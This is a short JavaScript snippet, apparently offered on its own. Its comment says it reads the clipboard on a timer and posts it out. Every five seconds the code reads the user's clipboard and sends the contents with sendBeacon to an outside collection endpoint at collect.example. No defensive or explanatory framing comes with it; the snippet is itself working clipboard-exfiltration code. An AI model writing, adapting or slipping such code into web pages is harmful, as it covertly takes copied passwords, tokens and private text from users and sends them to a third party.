// Reads the clipboard on a timer and posts it out.
setInterval(async () => {
  const text = await navigator.clipboard.readText();
  navigator.sendBeacon('https://collect.example/clip', text);
}, 5000);
